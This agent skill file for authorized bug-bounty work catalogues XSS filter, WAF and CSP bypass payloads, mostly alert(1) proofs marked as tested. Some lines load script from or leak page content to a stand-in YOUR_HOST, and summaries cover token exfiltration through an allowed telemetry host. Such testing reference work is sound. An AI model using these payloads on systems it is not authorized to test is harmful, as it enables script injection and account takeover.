---
name: bugbounty-xss-bypass
description: >
  Getting XSS to run when something blocks it, on authorized targets. Use for filter, sanitizer and WAF bypasses, Content Security Policy (CSP) bypass and nonce leaks, web workers, and payloads without parentheses.
---

# Bug bounty: XSS filter and CSP bypass

## Scope rule

Test only targets the user is authorized to test. Read the program's rules first. If scope is unclear, ask
before sending traffic. Use the user's own test accounts, read the least data that proves impact, and do not
run denial-of-service or destructive tests.

## Filter and WAF bypasses

First learn how the filter behaves: does it block the request, rewrite the input or truncate it? Remove one part at a time to find the trigger. (Tips image 38)

- **Tag blocklist:** use other tags and handlers. Even an unknown tag accepts events: `<x onclick=alert(1)>click</x>`. (Bootcamp p.152; Tips image 38)
- **Complete-tag matching:** leave the tag unclosed, as in `<script src=//YOUR_HOST/?c=`; the following markup is absorbed into the attribute. Also try a malformed closing tag such as `</script/x>`. (Zseano p.21)
- **Case:** `<ScRiPt>` against a case-sensitive match. (Bootcamp p.152)
- **Single-pass removal:** nest the string so that removal rebuilds it: `<scr<script>ipt>`. (Bootcamp pp.153-154)
- **Quotes blocked:** build strings with `String.fromCharCode(...)`. (Bootcamp pp.152-153)
- **Spaces blocked:** separate with a slash: `<svg/onload=alert(1)>`. (Tips image 38)
- **Keyword match inside an attribute:** use HTML entities, which the browser decodes first: `<img src=x onerror=&#x61;lert(1)>`. Leading zeros also work. (Tips image 38)
- **Extra decoding:** if the app URL-decodes twice, double-encode. If it maps unusual Unicode to ASCII, try look-alike brackets. (Tips image 38)
- **Encoded entities:** if `<` comes back encoded, send `%26lt;` and `%253C` and see whether either returns as a raw bracket. (Zseano p.20)
- **Injected `<base>`:** `<base href="https://YOUR_HOST/">` makes later relative script URLs load from you. Useful when inline script is blocked. (Tips image 38)
- **WAF:** fingerprint it with `wafw00f`, then look for published bypasses for that product before spending hours on payloads. (Playbook 1 pp.127-129)
- **Parameter names:** a WAF may inspect values only. If the page reflects names as well, put the payload in the name. (Zseano p.19)
- **`>` inside an attribute:** a pattern such as `<script[^>]+src` stops at the first `>`, so put one in a dummy attribute: `<script a=">" src=//YOUR_HOST/x.js></script>`. (WSTG pp.222-223)
- **Repeated parameters:** if the server joins duplicates, split the payload across them. (WSTG p.223; Brute XSS p.10) How they are joined depends on the platform, so check with two plain markers first.
- **Tag stripping:** when everything between `<` and `>` is removed and you are inside an attribute, break the blocked word with a dummy tag: `" o<x>nfocus=alert(1) autof<x>ocus x="`. (Brute XSS p.15)
- **Input forced to upper case:** HTML ignores case but JavaScript does not. Write the handler's code as numeric entities. (Brute XSS p.14)
- **Parentheses blocked:** `` alert`1` ``, or entities inside an event attribute: `alert&lpar;1&rpar;`. (Brute XSS pp.14, 28)
- **Word blocked in JavaScript:** Unicode escapes work in names (`\u0061lert(1)`), as do computed properties (`top['al'+'ert'](1)`). (Advanced XSS p.17; Brute XSS p.29)
- **Event handlers blocked:** use an element that navigates (`<form><button formaction=javascript:alert(1)>`), or an SVG `<animate>` or `<set>` that writes the link's `href`. (Brute XSS pp.15, 17-18)
- **Short or inspected input:** keep the reflected part small and read the rest from the fragment, which is not sent to the server: `eval(location.hash.slice(1))`. (Advanced XSS p.36; Brute XSS p.30)
- **Entities inside a script block:** normally they stay encoded. If you can place an open `<svg>` before that block, the parser treats it as SVG and decodes them, so an encoded quote works again. (Brute XSS p.37)
- **Format checks:** an address validator may accept a quoted local part, `"<svg/onload=alert(1)>"@x.y`; a loose numeric check may accept `1<svg onload=alert(1)>`. (Brute XSS pp.13, 19)
- Note: UTF-7, null bytes inside tag names and dynamic CSS expressions appear in older lists. Current browsers do not honour them. Null bytes can still confuse a server-side filter.

## Tested payload kit

Payloads from JS Hackers. **Tested** means it ran in desktop Chrome 159 on a local page (December 2026). Swap `alert(1)` for `print()` when a cross-origin frame blocks `alert`. (JS Hackers p.77)

### Parentheses blocked

| Payload | When to pick it | Result |
|---|---|---|
| `throw onerror=alert,1` | Shortest; no `;` either (p.18) | Tested |
| `{onerror=eval}throw"=alert\x281\x29"` | Run any code; the `=` turns Chrome's "Uncaught" prefix into an assignment (pp.16-17) | Tested |
| `try{throw onerror=alert}catch{throw 1}` | A filter looks for `onerror=` next to the value (p.18) | Tested |
| `` setTimeout`alert\x281\x29` `` | Backticks allowed; `eval` does not work this way (p.19) | Tested |
| ``Function`x${'alert\x281\x29'}``` `` | Backticks and `${}` allowed (p.19) | Tested |
| `` Reflect.apply.call`${alert}${window}${[1]}` `` | Call any function with chosen arguments (p.21) | Tested |
| `` Reflect.set.call`${location}${'href'}${'javascript:alert(1)'}` `` | Assignment with `=` blocked (p.21) | Tested |
| `'alert\x281\x29'instanceof{[Symbol.hasInstance]:eval}` | Backticks also blocked (p.22) | Tested |
| `valueOf=alert;window+1` | Quick proof only; you cannot pass an argument (pp.15-16) | Tested |

(JS Hackers, pages in the table)

- **Semicolon blocked:** use a block as above, or a line break. U+2028 and U+2029 count as line breaks and are often missing from filters. They also end a `//` comment you are stuck in. Tested. (JS Hackers pp.17, 71)
- **`document` and `window` names blocked** in a handler: `<img src onerror=defaultView.alert(1)>` or `event.composedPath().pop().alert(1)`. In SVG the variable is `evt`. Tested. (JS Hackers pp.34-35) The book's `event.path` form no longer works in Chrome.
- **Letters and digits blocked:** any script can be written with only `[]()!+`. Use a JSFuck encoder rather than building it by hand. Expect thousands of characters, so check the length limit first. (Idea: JS Hackers pp.56-66; tool `(general knowledge)`)

### Stuck inside a script block

| Situation | Send | Result |
|---|---|---|
| Quotes escaped, `<` and `>` not | `</script><img src onerror=alert(1)>` (p.68) | Tested |
| `</script>` blocked, and a second reflection sits in a later attribute | First: `<!--<script>`; second: `</script><img src onerror=alert(1)>` (pp.68-69) | Tested |
| The script sits inside `<svg>` | `&quot;-alert(1)//`; entities are decoded there (p.69) | Tested |
| You can call `import()` | `import('data:text/javascript,alert(1)')` (p.72) | Tested |

(JS Hackers, pages in the table)

### `javascript:` link filtered

Tested by clicking the link. (JS Hackers pp.24-25, 74-76)

- **Colon or parentheses blocked:** `javascript&colon;alert&lpar;1&rpar;`, or `alert&grave;1&grave;`.
- **Word blocked:** `jav&NewLine;as&Tab;cript:alert(1)`, or `&#106avascript:alert(1)`. A numeric entity needs no semicolon and accepts leading zeros. With hex, the next letter must not be a hex digit.
- **Characters that are ignored:** tab, LF and CR anywhere in `javascript`, and codes 1-32 before it. Code 0 works only when script sets the property, not in HTML.
- **Between a function name and `(`:** about 25 whitespace characters are accepted, including U+FEFF: `alert&#65279;(1)`.

### Handlers that need no click

| Payload | Result |
|---|---|
| `<details ontoggle=alert(1) open>` (p.76) | Tested |
| `<svg><animate onbegin=alert(1) attributeName=x dur=1s>` (pp.76-77) | Tested |
| `<x onfocus=alert(1) autofocus tabindex=1>`; `onfocusin` also works (pp.77-78) | Tested |
| `<body onpopstate=alert(1)>`, framed, with the frame's `#` changed (p.77) | Event tested; framed form not |
| `<body onmessage=print()>`, framed, then `postMessage` (p.77) | Not tested |
| `<xss onafterscriptexecute=alert(1)><script>1</script>` (p.76) | Firefox only per the book; silent in Chrome |
| `<body onunhandledrejection=alert(1)>` (p.76) | Firefox only per the book; silent in Chrome |

(JS Hackers, pages in the table)

Did not fire in my Chrome test, so do not rely on them: `navigation.navigate('javascript:...')` (p.71), an SVG `<use>` with a `data:` URL (p.74) and `ontransitionend` started by focus (p.78).

### Move the payload out of the filter's sight

- `<iframe src=//TARGET name=alert(1)>` puts code in `window.name`, and the injected part shrinks to `eval(name)`. This needs a page that allows framing. Tested with a same-origin frame. (JS Hackers p.70)

### Find your own bypass

When a known list fails, ask the browser which characters it accepts. Paste into DevTools and move the `${}` to another position. (JS Hackers pp.24-31)

```js
let log=[], a=document.createElement('a');
for(let i=0;i<=0x10ffff;i++){ a.href=`java${String.fromCodePoint(i)}script:`; if(a.protocol==='javascript:') log.push(i) }
log   // Chrome 159: 9,10,13
```

- For HTML parsing, set `div.innerHTML` and test with `querySelector`. For JavaScript syntax, use `eval` inside `try`. (JS Hackers pp.26-30)
- Repeat every hit in real HTML, since the DOM and the parser disagree. (JS Hackers pp.24-25)

### Learn the event-handler rule

The form feed, backslash, constructor and `data:` points below were confirmed in Chrome 159.

- **Made-up handler.** Send `onclimbatree=x`. If it passes, the filter has a list, so try rarer real handlers. If it is removed, the filter matches every `on...`. (WHA p.520)
- **Form feed before the `=`.** `<svg onload%0C=alert(1)>` may pass a rule that expects only a normal space there. (WHA pp.522-523)
- **Decoded once by the filter.** If your entities come back as plain text, encode them twice. One Laravel filter decoded once, checked, then printed a working link. (WHA pp.529-531)
- **Quotes escaped, backslash not.** In a script string, `\";alert(1)//` turns the filter's backslash into plain text and ends the string. (WHA pp.532-533)
- **`eval` blocked:** `[].constructor.constructor("alert(1)")()`. (WHA p.528)
- **Check the origin.** A `data:` page in `<object>` runs in a null origin, so its alert proves nothing about the site. (WHA p.516)

### Split, shorten or hide the payload

| Block | Send | Chrome 159 |
|---|---|---|
| Each field is too short, several reflect | `?a="><script>/*&b=*/alert(1);/*&c=*/</script>`; the markup between becomes a comment (WAHH2 pp.507-508) | Tested |
| Long field filters `"<>`, short ones do not | Open and close the script in the short fields, put the code in the long one (WAHH2 p.508) | Same method |
| Very short limit | `<script>eval(unescape(location))</script>` with `#%0Aalert(1)`; `http:` is read as a label and `//` as a comment (WAHH2 p.509) | Tested |
| Filter matches `<script>` or `<img ` exactly | `<script/anyjunk>`, `<img/anyjunk/onerror=alert(1) src=a>` (WAHH2 p.497) | Tested |
| Filter pairs up brackets | `<<script>alert(1);//<</script>` (WAHH2 p.499) | Tested |
| `eval(` blocked | `'alert(1)'.replace(/.+/,eval)` (WAHH2 p.502) | Tested |
| `.` blocked | `with(document)alert(cookie)` or `document['cookie']` (WAHH2 p.502) | `with` tested |

- **Several cleaning steps in order.** If `<script>` is removed first and `<object>` second, `<scr<object>ipt>` is rebuilt after the first step has finished. (WAHH2 p.505)
- **You choose the charset.** Look for a `charset` parameter in requests. A different encoding may pass the filter. (WAHH2 pp.500-501) Note: UTF-7 is gone from browsers; test any other charset in a current one.

## CSP

Read the full policy first. `script-src` controls script and falls back to `default-src`. (Playbook 2 pp.237-240)

- **`'unsafe-inline'` in `script-src`:** inline handlers and script blocks run. (Playbook 2 pp.239, 241)
  Note: browsers ignore it when a nonce or hash is also present.
- **Wildcard sources:** `*` lets you load a script from any host. (Playbook 2 p.241)
  Note: the book equates this with no CSP, but `*` alone does not allow inline script, `eval` or `data:`.
- **`data:` in `script-src`:** `<script src="data:text/javascript,alert(1)"></script>`. (Playbook 2 pp.241-242)
  Note: the book's `data:` iframe is governed by `frame-src` and runs in an opaque origin, so it does not prove XSS on the target.
- **JSONP on an allowed host:** load the endpoint as a script with your code as the callback: `<script src="https://ALLOWED_HOST/api?callback=alert(1)//"></script>`. (Playbook 2 pp.242-243)
  Note: you still need markup injection to add the script tag, and many endpoints now restrict callback characters. Do not rely on the book's example endpoint.
- **CSP injection:** if a parameter is reflected into the header, try to add your own source or directive. (Playbook 2 pp.243-244)
  Note: when a directive is repeated the first one wins, so a late injection may need `script-src-elem` or another directive not already set.
- **`'self'` in `script-src`:** look for any same-origin URL that returns your text as script: an uploaded `.js` file or a JSONP route. (Brute XSS p.21)
- **Injection through `innerHTML` under CSP:** an added `<script>` does not run, but one inside `<iframe srcdoc>` does, if its URL is allowed. (Brute XSS p.35) The frame inherits the page's CSP and origin. `(general knowledge)`
- A nonce that never changes can simply be copied into your tag. (Brute XSS p.21) Compare it across several loads, including cached pages. `(general knowledge)`
- Missing `base-uri` permits the `<base>` trick; allowed CDNs that host old AngularJS are another common gap. `(general knowledge)`

- **`data:` in `script-src`:** `<iframe srcdoc='<script src="data:text/javascript,alert(document.domain)"></script>'></iframe>` runs in the page's origin. (WHA pp.214-215) The frame and origin were confirmed in Chrome 159, without a CSP.

### When the sanitizer and the browser disagree (mutation XSS)

The sanitizer parses your text once and the browser parses its output again. Tags that are read differently each time can turn safe text into markup. (WHA pp.225-229)

- Look for `noscript`, `style`, `title` or `textarea` among the allowed tags. `noscript` is read one way with scripting on, another way with it off.
- Known case, Mozilla bleach (CVE-2020-6802): `<noscript><style></noscript><img src=x onmouseover=alert(1)>`. (WHA pp.225-229)
- Find the sanitizer's name and version first, then test that version on your own machine.

## CSP bypasses and leaks

### Allowed telemetry host as an exfiltration channel
- **When:** you control where a sensitive POST goes, but `connect-src` allows only the target and monitoring vendors.
- **Test:** for each allowed vendor, ask whether your own tenant can receive data on that host and read it back. Try ingest paths documented for other vendor hosts, with credentials in the path if you cannot set headers.
- **Why:** the allowlist trusts a host shared by all the vendor's customers. In the New Relic case the API key worked inside the path, and rejected events were readable through `NrIntegrationError`, capped at 100 characters.
- **Impact:** login token leak and account takeover. (CTBB: New Relic CSP) Use a dummy or your own token.

### Nested response splitting
- **When:** CRLF injection into a response header, with `script-src 'self'`.
- **Test:** split once to inject HTML whose `<script src>` points at the same endpoint, with a double-encoded second split that returns JavaScript.
- **Why:** the script really is same-origin. The leftover original body breaks the syntax, so cut it off: inject `Content-Length` if absent, inject `Transfer-Encoding: chunked` on HTTP/1.1, or add `//AAAA...` until the fixed length truncates the rest.
- **Impact:** reflected XSS despite a strict policy. (CTBB: Nested splitting)

### Nonce leak through `<math>`
- **When:** server-side HTML injection sits just before a nonced script, and styles are allowed.
- **Test:** end the injection with an unclosed `<math>`, then match the nonce with CSS attribute selectors or `attr()`. Keep the CSP header active, or the test gives false positives.
- **Why:** nonce hiding did not apply to elements parsed in the MathML namespace.
- **Impact:** limited. You also need a second, client-side injection that can use the leaked nonce; the author knew of no real case. (CTBB: Nonce leak)

## XSS in awkward places

### XSS inside a Web Worker
- **When:** your script runs in a worker, with no DOM, `alert` or `localStorage`.
- **Test, in order:** same-origin `fetch` with absolute URLs; `postMessage` to unsafe handlers in the main window; IndexedDB values the page later renders; `caches` entries that a service worker serves as HTML or JavaScript.
- **Chrome-only fallback:** create an HTML `Blob` URL in the worker and send it to your page. When the user drags something there, swap the drag data for the blob URL and open a full-size popup as the drop area.
- **Why:** blob URLs keep the target's origin, and a drop navigates without an initiator, which avoids the cross-origin block.
- **Impact:** full page XSS. (CTBB: Worker XSS)

### Calling functions without call syntax
- **When:** an expression language, message handler or WAF blocks calls but lets you build objects from existing functions.
- **Test:** set `toString` or `valueOf` to a reachable function and force coercion (`+1`), or place a function at `toJSON` before `JSON.stringify`. Look for library methods shaped like `this.a(this.b)`; jQuery's `$.fn.addBack` is one.
- **Why:** coercion calls the method with `this` set to your object, so you control both function and argument.
- **Impact:** DOM XSS in the Vega charting library (CVE-2025-59840). (CTBB: Vega toString) `toJSON` and `addBack` come from labs. (CTBB: Challenge One; CTBB: Challenge Two)

### Smaller notes
- If input lands before `<body>`, a blocklist may miss `<frameset><frame src="javascript:alert(origin)"></frameset>`. (CTBB: HTML facts)
- User-defined macros may shadow built-ins for the whole page. On GitHub, a MathJax `\def` in an issue changed how the README rendered. Fixed by disabling the `newcommand` package. Impact is content spoofing. (CTBB: MathJax)

## Research sources

- New Relic CSP: "Bypassing CSP with New Relic Custom Events", Justin Gardner. https://lab.ctbb.show/writeups/bypassing-csp-new-relic-custom-events-cspt
- Nested splitting: "CRLF Injection Nested Response Splitting CSP Gadget", Tang Cheuk Hei. https://lab.ctbb.show/research/crlf-injection-nested-response-splitting-csp-gadget
- Nonce leak: "Leaking CSP nonces with CSS & MathML", Jorian Woltjer. https://lab.ctbb.show/research/leaking-csp-nonces-css-mathml
- Worker XSS: "Exploiting Web Worker XSS with Blobs", Jorian Woltjer. https://lab.ctbb.show/research/Exploiting-web-worker-XSS-with-blobs
- Vega toString: "Vega CVE-2025-59840 - Unusual XSS Technique toString gadget chains", Nick Copi. https://lab.ctbb.show/research/CVE-2025-59840-unusual-xss-technique-toString-gadget-chains
- Challenge One: "Challenge One - Strange XSS Writeup", Nick Copi. https://lab.ctbb.show/writeups/challenge-one-strange-xss
- Challenge Two: "Challenge Two - Writeup For Stranger XSS", Nick Copi. https://lab.ctbb.show/writeups/challenge-two-stranger-xss
- HTML facts: "HTML facts: <input type="image"> and a <frame> XSS bypass", Jorian Woltjer. https://lab.ctbb.show/research/html-facts-input-image-frame-xss
- MathJax: "MathJax macro redefinition allows overriding built-in operators", Matt H. https://lab.ctbb.show/writeups/mathjax-macro-redefinition-overrides-builtin-operators

Products named are examples, not targets. Fix status is as each article gave it.

## Script gadgets

A library already on the page may read `data-` or other attributes and turn them into code, so markup with no script tag runs under CSP nonces, `strict-dynamic`, sanitizers or WAFs. (Script Gadgets pp.1-3, 7) List the page's JavaScript libraries and versions, then look for ones that evaluate DOM attributes (for example Knockout-style bindings). (p.5)

## Citations

- Script Gadgets = Code-Reuse Attacks for the Web: Breaking XSS Mitigations via Script Gadgets (Lekies et al.)

Page numbers are PDF pages. Lines marked `Note:` or `(general knowledge)` do not come from a source.
Payloads were not run against a live app, so verify them.

- Bootcamp = Bug Bounty Bootcamp (Vickie Li)
- Playbook 1 = Bug Bounty Playbook 1 (Ghostlulz)
- Playbook 2 = Bug Bounty Playbook 2 (Ghostlulz)
- Tips (screenshots, by image number)
- Zseano = Zseano's methodology
- WSTG = OWASP Web Security Testing Guide 4.2 (CC BY-SA)
- Advanced XSS (Golubovic)
- Brute XSS = Brute XSS Cheat Sheet
- JS Hackers = JavaScript for Hackers (Gareth Heyes, 2022)
- WAHH2 = The Web Application Hacker's Handbook, 2nd edition (Stuttard, Pinto, 2011), 914-page PDF
- WHA = Web Hacking Arsenal (Rafay Baloch, CRC Press, 2025), 578-page PDF

## Related skills

`bugbounty-xss`, `bugbounty-csrf`, `bugbounty-clickjacking`, `bugbounty-cors`, `bugbounty-postmessage`, `bugbounty-open-redirect`, `bugbounty-prototype-pollution`, `bugbounty-cspt`
